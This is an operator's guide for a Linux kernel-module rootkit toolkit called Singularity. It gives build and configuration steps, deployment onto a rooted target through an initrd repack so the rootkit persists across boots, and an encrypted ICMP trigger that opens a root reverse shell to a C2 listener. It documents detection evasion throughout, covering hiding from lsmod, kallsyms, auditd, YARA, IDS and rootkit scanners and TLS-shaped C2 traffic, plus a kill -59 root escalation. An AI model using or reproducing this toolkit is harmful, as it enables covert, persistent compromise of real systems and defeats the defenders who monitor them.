# OPERATOR GUIDE — Singularity Toolkit

Production-ready LKM rootkit toolkit: build once, deploy to any target.

## Overview

```
┌──────────────┐    ┌──────────────┐    ┌──────────────┐
│  Your machine │    │    Target     │    │   C2 Server   │
│              │    │              │    │              │
│  make release │───▶│  install.sh   │    │  nc -lvnp    │
│  (build .ko,  │    │  (deploy      │    │  <C2_PORT>    │
│   blob, stager,│   │   stager+blob │    │              │
│   loader)     │    │   + cron)     │    │              │
└──────────────┘    └──────┬───────┘    └──────▲───────┘
                           │                     │
                    ICMP seq=1337 ──────────────┘
                    + payload "SINGTRIG"
                    → PTY root shell
```

## Prerequisites

**Build machine:**
- Linux (any distro)
- GCC
- Kernel headers for the target kernel (see Cross-Kernel Build)

**Target:**
- Linux kernel 6.x (tested: 6.8.0-147)
- Root access
- `modules_disabled = 0` (`cat /proc/sys/kernel/modules_disabled`)
- No secure boot (or module signing disabled)

**C2 server:**
- Any host reachable from target
- `nc` or custom listener on C2_PORT

## Configuration

Edit `config.mk` before building:

```makefile
C2_IP = 10.0.0.1          # C2 server IP (where reverse shell connects)
C2_PORT = 443              # C2 port (443 blends with HTTPS)
MODULE_NAME = net_core_helper  # Module name (must NOT contain "singularity")
LOADER_PATH = /var/lib/.system_kd  # Where loader binary is staged on target
STAGER_PATH = /var/lib/.config_helper  # Where stager binary is deployed
BLOB_PATH = /var/lib/.system_cache_data  # Where encrypted blob is deployed
```

**Critical rules:**
- `C2_IP` must be the C2 server's IP, not the target's
- `C2_PORT` must match your listener port
- `MODULE_NAME` must not contain identifiable strings
- `LOADER_PATH` must not match hidden patterns (no "singularity", "jira", etc.)

## Build

### Same-kernel build (target kernel = build machine kernel)

```bash
make release
```

Produces in `release/`:
| File | Purpose |
|---|---|
| `blob.bin` | chacha20-encrypted .ko (YARA-proof) |
| `stager` | Generic blob loader (zero fingerprint) |
| `loader` | Revshell PTY agent (connects C2 on trigger) |
| `chacha_tool` | Encrypt/decrypt utility (for debugging) |

### Cross-kernel build (target kernel ≠ build machine kernel)

**Option A: Target kernel headers installed on build machine**

```bash
# Install headers for target kernel (Debian/Ubuntu example)
apt install linux-headers-6.8.0-147-generic

# Build for that kernel
make release TARGET_KVER=6.8.0-147-generic
```

**Option B: Headers from target machine**

```bash
# On target: copy headers
tar czf /tmp/headers.tar.gz /lib/modules/$(uname -r)/build /usr/src/linux-headers-$(uname -r)

# On build machine:
mkdir -p /opt/target-headers
tar xzf headers.tar.gz -C /opt/target-headers
make release TARGET_KVER=6.8.0-147-generic KDIR=/opt/target-headers/lib/modules/6.8.0-147-generic/build
```

**Option C: Build on the target itself (simplest)**

```bash
# Copy source to target, build there
scp -r singularity/ target:/tmp/
ssh target "cd /tmp/singularity && make release"
```

## Deploy (kernel-level persistence)

```bash
# Copy release artifacts to target
scp -r singularity/ target:/tmp/

# On target (as root):
cd /tmp/singularity
sudo bash persist/install.sh dist
```

This deploys:
1. **initrd repack** — module blob + stager injected into the initrd
   `local-bottom` stage: module loads on every boot BEFORE switch_root,
   with zero userspace persistence (no cron, no systemd unit, no daemon).
   Original initrd is backed up to `/boot/initrd.img-$KVER.pre-nch`.
2. Loader → `/var/lib/.system_kd` (the only file on disk; the module
   execs this path on ICMP trigger).

Module loads immediately via stager, and on every boot via the initrd.
The blob and stager live only inside the initrd — after boot they are
gone from memory and were never on the rootfs.

**Warning:** the install repacks `/boot/initrd.img-$(uname -r)` in place.
The repack is sanity-checked (zstream valid, blob present) before the
original is replaced, and the original is kept as `.pre-nch`. If the
target fails to boot, select the previous kernel in GRUB (Advanced
options) and run `update-initramfs -u` to restore.

**Do NOT run `update-initramfs` on a deployed target** — it regenerates
the initrd from `/etc/initramfs-tools` and wipes the injected module.
Uninstall first, then re-deploy after any kernel/initramfs update.

## Trigger Reverse Shell

```bash
# On C2 server:
nc -lvnp 443

# From anywhere (must use target's IP as source or run on target):
python3 scripts/trigger.py <target_ip>
```

The trigger sends ICMP echo with:
- Sequence number: **1337**
- Payload: **chacha20-encrypted** — `[12B nonce][12B ct]`, where the
  ciphertext decrypts to `SINGTRIG` magic + unix timestamp. Requires the
  same `TRIGGER_SECRET` as the module build (config.mk). The timestamp
  window is ±30 seconds (anti-replay); the trigger must be sent from a
  clock-synced machine. No plaintext signature on the wire — IDS rules
  matching `content:"SINGTRIG"` will not fire.
- The first bytes the C2 receives are a TLS-record-shaped prefix
  (`16 03 01 ...`) so flow classification sees "TLS to port 443".
  Skip 29 bytes before the raw PTY stream.

The target's kernel module intercepts this and spawns a PTY root shell that connects back to `C2_IP:C2_PORT`.

**Verify shell:**
```bash
# In the nc session:
id -u        # should print 0
hostname     # target hostname
```

## Verify Deployment

Run on target:

```bash
make test
```

Tests:
1. Pattern hiding active (module armed)
2. No kernel oops
3. No auditd finit_module events
4. ICMP trigger → PTY root shell (id -u = 0)
5. No plaintext .ko on disk
6. Persistence footprint: no cron lines, loader staged, initrd backup present

Exit 0 = all pass.



## Uninstall

```bash
sudo bash persist/uninstall.sh
sudo reboot
```

This restores the original initrd from `/boot/initrd.img-$KVER.pre-nch`
and removes the loader. After reboot the module is gone and the boot
chain is byte-identical to pre-deploy.

**If the initrd backup is missing**, restore with `update-initramfs -u -k $KVER`
(from a clean boot, module NOT loaded).

**NEVER** run `update-initramfs` or `depmod -A` on a target where the
module is loaded — this causes boot hang on some systems.

## Stealth Properties

| Property | Status |
|---|---|
| YARA scan (blob) | 0/4 Elastic rules match (chacha20 encrypted) |
| YARA scan (stager) | 0 rootkit strings |
| lsmod / /proc/modules | Module hidden (self-hide) |
| /proc/kallsyms | Symbols zeroed |
| enabled_functions (ftrace) | tramp: lines filtered |
| auditd module load | Suppressed (netlink filter) |
| ksentinel (ftrace integrity monitor) | 0 violations — coexists in both load orders |
| chkrootkit / rkhunter / ClamAV | clean while armed (generic warnings only) |
| Port fingerprint | Port 443 (HTTPS-like); module blocks new binds on hidden port |
| ICMP auth | chacha20-encrypted payload + ±30s timestamp window (anti-replay) |
| C2 traffic | TLS-record-shaped prefix; flow classifies as TLS |
| Loader at rest | Embedded in the module; exec'd from tmpfs (RAM) and unlinked — no loader file on the rootfs |
| Persistence at rest | initrd-embedded (kernel-level); **no plaintext .ko, no cron, no systemd unit, no daemon** |
| Disk artifacts (honest) | **4 artefacts**, not zero: repacked initrd (payload inside), `/var/lib/net_core_helper_payload/`, `/etc/initramfs/post-update.d/zz-netcore`, and (while blocked by us) the live initrd which is now unlink-protected. No initrd backup copy is kept. |
| Initrd camouflage (v6, F2) | DISABLED — 2 host crashes; initrd size/md5 delta visible to FIM (known limitation) |
| mod_tree (v6, F3.1) | within_module → nch_self range check — VERIFIED stable; mod_tree entry removal code exists but untested (disabled) → Volatility `linux.hidden_modules` still finds it |
| Bolt-on protections | `unlink`/`unlinkat`/`rename`/`renameat2` denied for pattern paths + live initrd (unlock: `/var/lib/net_core_helper_unlock`); bind :443 (v4+v6) → EADDRINUSE; persistence survives `update-initramfs -u` via post-update hook |
| Known leak | blob+stager are plaintext inside the initrd cpio and the ChaCha key is prefixed to the blob — offline decryption is trivial |

## Troubleshooting

**Module doesn't load at boot:**
- Check `cat /proc/sys/kernel/modules_disabled` (must be 0)
- Check initrd backup exists: `ls /boot/initrd.img-$(uname -r).pre-nch`
- Verify the blob is inside the initrd: `lsinitramfs /boot/initrd.img-$(uname -r) | grep system_cache`
- Manually load: `dist/stager dist/blob.bin`

**ICMP trigger doesn't fire:**
- Trigger must be sent as root (raw socket) and from a clock-synced machine
- Verify `TRIGGER_SECRET` in config.mk matches the module build
- Verify source IP matches `C2_IP` in config.mk (or run trigger on target itself)
- Check loader exists at LOADER_PATH from config.mk


**Reverse shell doesn't connect:**
- Check C2 listener is running: `nc -lvnp 443`
- Check C2_IP in config.mk matches your listener
- Check C2_PORT matches
- Note: module blocks new binds on hidden port — use a different port for testing if needed

**Build fails:**
- Check kernel headers: `ls /lib/modules/$(uname -r)/build`
- For cross-kernel: ensure TARGET_KVER headers are installed
- Check GCC version matches kernel build compiler

**Kernel panic / boot hang:**
- Do NOT run `update-initramfs` or `depmod -A` on a loaded system
- If boot fails after install: pick the previous kernel in GRUB
  (Advanced options), then restore:
  `sudo cp /boot/initrd.img-$KVER.pre-nch /boot/initrd.img-$KVER`

## File Reference

```
singularity/
├── config.mk              # Per-target configuration (edit this)
├── Makefile               # Build system (make release / make test)
├── OPERATOR.md            # This guide
├── main.c                 # Module entry point
├── modules/               # Kernel module source (incl. icmp_chacha.c)
├── ftrace/                # ftrace hooking framework
├── include/               # Headers (trigger_secret.h generated at build)
├── loader/
│   ├── loader.c           # Revshell PTY agent (TLS-shaped prefix)
│   ├── chacha20.c         # Shared cipher
│   └── chacha_tool.c      # Encrypt/decrypt tool
├── persist/
│   ├── stager.c           # Blob loader (runs from initrd)
│   ├── initrd_hook        # initrd local-bottom script (kernel persistence)
│   ├── install.sh         # Deploy: initrd repack + loader
│   └── uninstall.sh       # Restore original initrd + cleanup
├── scripts/
│   └── trigger.py         # Encrypted ICMP trigger (chacha20)
├── test/
│   └── e2e_test.sh        # E2E validation suite
└── obfuscator/            # Symbol randomizer (optional)
```


## Kernel 6.1 (Debian 12) — verified 2026-11-10

Toolkit v7 builds and runs on kernel 6.1.0-54-cloud-amd64 (full-feature, no OFF switches):

- `make release RELEASE_ALLOW_DEFAULT=1` → all 4 artifacts, rc=0
- insmod rc=0, self-hide at +5s (`/proc/modules` 0, taint 0, kallsyms clean)
- pattern hiding verified (ls/stat/ENOENT)
- **ICMP trigger → PTY root shell verified end-to-end** (`id -u` = 0, `PTY_OK`), 0 oops

### Unload policy (all kernels)
In-place `rmmod`/`delete_module` of the hidden module is **not supported by design**:
`free_module` unmaps the module text before any in-hook unload path can return, and every
mechanism (redirect `regs->ip`, tail-jmp, call-orig) crashed on 6.1. The supported removal
path is `persist/uninstall.sh` + reboot (v4 semantics, verified). A `delete_module` syscall
against the hidden name fails gracefully with ENOENT — no crash, module stays hidden.

### 6.1-specific fixes baked into v7
- ftrace helper: `installed` flag + `fh_install_hooks_optional()` (kernel-specific symbols like
  `ctnetlink_dump_table` may be absent; partial install is fine).
- `nch_set_ip()` version-aware IP write (6.1 ftrace_regs layout differs from pt_regs).
- reset_tainted kthread stays resident (kthread_stop safety).
- exit path mirrors init guards (no unregister of never-registered ops).
- selfdefense `hook_find_module` masks the module name only while hidden.
- ICMP spawn: UMH argv/envp in static storage; no unlink race; no double-putname.
- version guards use raw `LINUX_VERSION_CODE` numbers (396288 = 6.12, 393728 = 6.4, 394240 = 6.6).


## Manual privilege escalation — `kill -59`

Restored in v8 for parity with upstream. Sending signal 59 to any PID (or to `$$`) hides the
sender's process tree and replaces the receiver's credentials with uid/gid 0:

```
kill -59 $$          # this shell becomes root and disappears from /proc
kill -59 <PID>       # escalate an existing process
```

Tradeoff: `kill -59` is a detection oracle (the uid flips to 0 and the tree vanishes at once).
The ICMP → in-memory loader route stays as the diskless alternative that never touches signals.
